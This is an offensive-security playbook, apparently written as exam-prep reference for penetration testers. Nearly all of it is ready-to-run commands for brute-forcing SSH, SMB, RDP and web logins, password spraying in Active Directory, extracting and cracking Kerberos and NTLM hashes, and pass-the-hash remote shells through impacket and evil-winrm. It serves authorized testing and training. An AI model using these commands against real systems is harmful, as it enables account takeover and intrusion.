# 04. Brute Force & Password Attacks Playbook

> **Legal & NDA Compliance Notice:** This playbook contains strictly general offensive security methodologies, public tool syntax, and training references for authorized penetration testing and lab environments. No proprietary INE exam content, spoilers, or flags are included.

A structured reference for **Online Brute Force, Lockout-Safe Password Spraying, and Offline Hash Cracking**—detailing tool selection, syntax, and post-compromise execution.

**Core Toolkit:** `hydra` · `medusa` · `netexec` · `kerbrute` · `hashcat` · `john` · `patator` · `ffuf` · `cewl` · `crunch`

> **Critical Active Directory Rule:** Never run high-volume single-account brute force against an AD domain user—it triggers account lockouts. Always enumerate the password policy first and execute **horizontal password spraying** (one password across all valid usernames).

---

## 0) Setup & Account Lockout Policy Verification

```bash
export IP=10.10.10.10
export DC=10.10.10.10
export DOMAIN=corp.local

# Always inspect the domain lockout threshold before spraying
netexec smb $DC -u '' -p '' --pass-pol
rpcclient -U '' -N $DC -c 'getdompwinfo'
```
**Operational Rule:** If `Account Lockout Threshold = 5`, test a maximum of 1–2 passwords per cycle and wait for the full lockout observation window to reset. If `Threshold = 0`, no automatic lockout is enforced.

---

## 1) Attack Strategy Matrix: Online vs. Offline

```text
Online Brute Force   -> Authenticates directly against live network services (SSH/FTP/SMB/HTTP)
   * Slower | Generates authentication logs | Subject to account lockouts
   * Tools: hydra, medusa, netexec, patator, ffuf

Offline Cracking     -> Recovers plaintext passwords from extracted cryptographic hashes
   * Orders of magnitude faster | Zero lockout risk | GPU-accelerated
   * Tools: hashcat, john

AD "Smart Brute"     -> Extract AS-REP or Kerberoast TGS hashes -> Crack offline
   * Stealthiest and highest-ROI credential attack in Active Directory
```

---

## 2) Wordlist Generation & Rule-Based Mutation

### Standard Wordlist Locations
```bash
/usr/share/wordlists/rockyou.txt
/usr/share/seclists/Passwords/
/usr/share/seclists/Usernames/
/usr/share/seclists/Passwords/Common-Credentials/best1050.txt
```

### Target-Specific Wordlist Generation
```bash
# Scrape custom keywords from target web pages
cewl -d 3 -m 5 http://$IP -w cewl.txt

# Generate pattern-based passwords (e.g., Pass@ + 3 digits)
crunch 8 8 -t Pass@%%% -o crunch.txt          # % = digit, @ = lowercase, ^ = symbol

# Generate corporate username permutations from full names
./username-anarchy -i names.txt > users.txt
```

### Rule-Based Mutation via Hashcat
```bash
# Expand custom wordlists with capitalizations, suffixes, and leetspeak
hashcat --stdout wordlist.txt -r /usr/share/hashcat/rules/best64.rule > mutated.txt
hashcat --stdout cewl.txt -r /usr/share/hashcat/rules/rockyou-30000.rule > mutated.txt
```

---

## 3) Online Service Brute Force

### Hydra Core Flags
```text
-l user        Single username       | -L users.txt   Username wordlist
-p pass        Single password       | -P pass.txt    Password wordlist
-t 4           Parallel threads      | -f             Stop on first valid pair | -V Verbose | -s PORT
```

### SSH (Port 22)
```bash
hydra -L users.txt -P pass.txt ssh://$IP -t 4 -f
netexec ssh $IP -u users.txt -p pass.txt
```

### FTP (Port 21)
```bash
hydra -L users.txt -P pass.txt ftp://$IP -f
```

### SMB (Port 445)
```bash
netexec smb $IP -u users.txt -p pass.txt --continue-on-success
hydra -L users.txt -P pass.txt smb://$IP
```

### RDP (Port 3389)
```bash
hydra -L users.txt -P pass.txt rdp://$IP -f
netexec rdp $IP -u users.txt -p pass.txt
```

### WinRM (Port 5985)
```bash
netexec winrm $IP -u users.txt -p pass.txt
```

### LDAP / MSSQL / MySQL / PostgreSQL
```bash
netexec ldap  $DC -u users.txt -p pass.txt
netexec mssql $IP -u users.txt -p pass.txt
hydra -L users.txt -P pass.txt mysql://$IP
hydra -L users.txt -P pass.txt postgres://$IP
```

### SMTP / POP3 / IMAP
```bash
hydra -L users.txt -P pass.txt smtp://$IP
hydra -l user -P pass.txt pop3://$IP
```

### HTTP Authentication Forms
```bash
# HTTP POST Login Form (specify path, POST body, and failure string F=)
hydra -l admin -P pass.txt $IP http-post-form '/login.php:username=^USER^&password=^PASS^:F=Invalid'

# HTTP Basic Auth
hydra -L users.txt -P pass.txt $IP http-get /admin/

# Clusterbomb Fuzzing via ffuf (tests every user x password combination)
ffuf -w users.txt:UF -w pass.txt:PF -u http://$IP/login   -X POST -d 'username=UF&password=PF'   -H 'Content-Type: application/x-www-form-urlencoded' -mode clusterbomb -fc 401
```
**Filtering Tip:** If the error message varies, match on a success indicator (`S=Welcome`) in Hydra or filter failed response byte sizes (`-fs <SIZE>`) in `ffuf`.

### Medusa & Patator
```bash
# Medusa
medusa -h $IP -U users.txt -P pass.txt -M ssh -t 4 -f

# Patator (granular response filtering)
patator ssh_login host=$IP user=FILE0 password=FILE1 0=users.txt 1=pass.txt   -x ignore:mesg='Authentication failed'
```

---

## 4) Active Directory Lockout-Safe Password Spraying

```bash
# 1) Enumerate valid domain users via Kerberos (no lockout triggered)
kerbrute userenum -d $DOMAIN --dc $DC /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt

# 2) Horizontal spray: one password across all discovered users
kerbrute passwordspray -d $DOMAIN --dc $DC users.txt 'Summer2024!'
netexec smb $DC -u users.txt -p 'Summer2024!' --continue-on-success

# 3) Targeted single-user spray (only when Lockout Threshold = 0)
kerbrute bruteuser -d $DOMAIN --dc $DC pass.txt targetuser

# 4) Test username == password (common in lab & service environments)
netexec smb $DC -u users.txt -p users.txt --no-bruteforce --continue-on-success
```

### Offline Kerberos Hash Extraction ("Smart Brute")
```bash
# Extract AS-REP hashes without credentials
impacket-GetNPUsers $DOMAIN/ -no-pass -usersfile users.txt -dc-ip $DC -format hashcat -o asrep.txt

# Extract Kerberoast TGS tickets with any valid domain account
impacket-GetUserSPNs $DOMAIN/user:pass -dc-ip $DC -request -o kerb.txt
```

---

## 5) Post-Compromise Remote Execution (Impacket & NetExec)

Once valid credentials or an NTLM hash are recovered, use the following tools to obtain interactive command execution:

### `impacket-psexec` (`SYSTEM` Shell — High Telemetry)
```bash
impacket-psexec $DOMAIN/user:'pass'@$IP
impacket-psexec -hashes :<NThash> $DOMAIN/user@$IP      # Pass-the-Hash
```
* Uploads a temporary binary and creates a Windows service to spawn an interactive `NT AUTHORITY\SYSTEM` shell.

### `impacket-wmiexec` (Stealthier Semi-Interactive Shell)
```bash
impacket-wmiexec $DOMAIN/user:'pass'@$IP
impacket-wmiexec -hashes :<NThash> $DOMAIN/user@$IP
```
* Executes commands over WMI without dropping a service binary on disk.

### `impacket-smbexec` & `impacket-atexec`
```bash
impacket-smbexec $DOMAIN/user:'pass'@$IP                # Service-based shell without binary upload
impacket-atexec  $DOMAIN/user:'pass'@$IP 'whoami'       # Single command via Task Scheduler
```

### `netexec` & `evil-winrm`
```bash
netexec smb $IP -u user -p 'pass' -x 'whoami'           # CMD execution
netexec smb $IP -u user -p 'pass' -X '$PSVersionTable'  # PowerShell execution
netexec smb $IP -u user -H <NThash> -x 'whoami'         # Pass-the-Hash

evil-winrm -i $IP -u user -p 'pass'
evil-winrm -i $IP -u user -H <NThash>
```

| Use Case | Recommended Tool |
| :--- | :--- |
| Immediate `SYSTEM` shell (telemetry acceptable) | `impacket-psexec` |
| Cleaner user-context interactive shell | `impacket-wmiexec` / `impacket-smbexec` |
| Single non-interactive command | `impacket-atexec` / `netexec -x` |
| WinRM (`5985`/`5986`) accessible | `evil-winrm` |
| NTLM hash only (Pass-the-Hash) | Any tool above with `-hashes :<HASH>` or `-H <HASH>` |

---

## 6) Offline Hash Cracking (`hashcat` & `john`)

### Identify Hash Format First
```bash
hashid 'HASH'
hashcat --identify hash.txt
nth --text 'HASH'          # name-that-hash
```

### Hashcat Attack Modes
```bash
# -a 0: Straight dictionary attack
hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt

# -a 0 + rules: Rule-based dictionary attack (highest efficiency)
hashcat -m 1000 hash.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# -a 3: Mask brute-force attack
hashcat -m 1000 hash.txt -a 3 '?u?l?l?l?l?d?d!'

# -a 1: Combinator attack
hashcat -m 1000 hash.txt -a 1 list1.txt list2.txt
```
**Mask Placeholders:** `?l` = `a-z` · `?u` = `A-Z` · `?d` = `0-9` · `?s` = symbols · `?a` = all printable ASCII.

### Essential Hashcat Modes Table
| Hash Algorithm / Format | Mode (`-m`) | Notes |
| :--- | :--- | :--- |
| MD5 | `0` | Raw MD5 |
| SHA1 | `100` | Raw SHA1 |
| NTLM | `1000` | Windows local SAM & Active Directory |
| NetNTLMv2 | `5600` | Captured via Responder / coercion |
| NetNTLMv1 | `5500` | Legacy challenge-response |
| Kerberoast (`$krb5tgs$`) | `13100` | Service account TGS tickets |
| AS-REP (`$krb5asrep$`) | `18200` | Pre-auth disabled accounts |
| DCC2 (`mscash2`) | `2100` | Cached domain credentials |
| sha512crypt (`$6$`) | `1800` | Modern Linux `/etc/shadow` |
| md5crypt (`$1$`) | `500` | Legacy Unix crypt |
| bcrypt (`$2*$`) | `3200` | Web applications (Blowfish) |
| MS Office 2013+ | `9600` | Encrypted `.docx` / `.xlsx` |
| PKZIP / WinZip | `13600` | Encrypted `.zip` archives |
| RAR5 | `13000` | Encrypted `.rar` archives |
| KeePass | `13400` | `.kdbx` password databases |

### John the Ripper
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT hash.txt
john --show hash.txt
john --incremental hash.txt

# Extract crackable hashes from files & archives
unshadow /etc/passwd /etc/shadow > unshadowed.txt
zip2john archive.zip > h ; rar2john archive.rar > h ; ssh2john id_rsa > h
office2john doc.docx > h ; keepass2john vault.kdbx > h
```

---

## 7) Web Content & Parameter Brute Force

```bash
gobuster dir -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html -t 50
ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt

# vHost / Subdomain fuzzing
ffuf -u http://$DOMAIN -H 'Host: FUZZ.$DOMAIN' -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fc 301,302

# Parameter discovery
ffuf -u 'http://$IP/page?FUZZ=test' -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs 0
```

---

## 8) Quick Service-to-Tool Selector

| Target Service / Objective | Recommended Tool |
| :--- | :--- |
| SSH / FTP / RDP / POP3 | `hydra` / `medusa` |
| SMB / WinRM / LDAP / MSSQL / RDP | `netexec` |
| AD Password Spraying & User Enum | `kerbrute` + `netexec` |
| HTTP Login Forms | `hydra http-post-form` / `ffuf clusterbomb` |
| Web Directories / vHosts / Params | `gobuster` / `ffuf` |
| Offline Hash Cracking | `hashcat` (GPU) / `john` (CPU) |
| Custom Wordlists & Mutations | `cewl` / `crunch` / `hashcat rules` |
| Hash Format Identification | `hashid` / `name-that-hash` |

---

## 9) Golden Rules (Avoiding Account Lockout & Wasted Cycles)

* **Check policy first:** Always verify lockout thresholds before spraying, and respect the reset window between attempts.
* **Exhaust passive leaks before online brute force:** Check SMB shares, LDAP descriptions, web configs, and `.git` repositories before launching noisy attacks.
* **Verify hash types before cracking:** Confirm the exact format with `hashid` or `hashcat --identify` so you never waste cycles on the wrong `-m` mode.
* **Prefer mutation rules over massive raw lists:** Running `rockyou.txt` with `best64.rule` consistently outperforms multi-gigabyte unmutated wordlists.

---
*Compiled by Mostafa Essam Mostafa (eCPPT) — Authorized Educational & Lab Reference Only.*
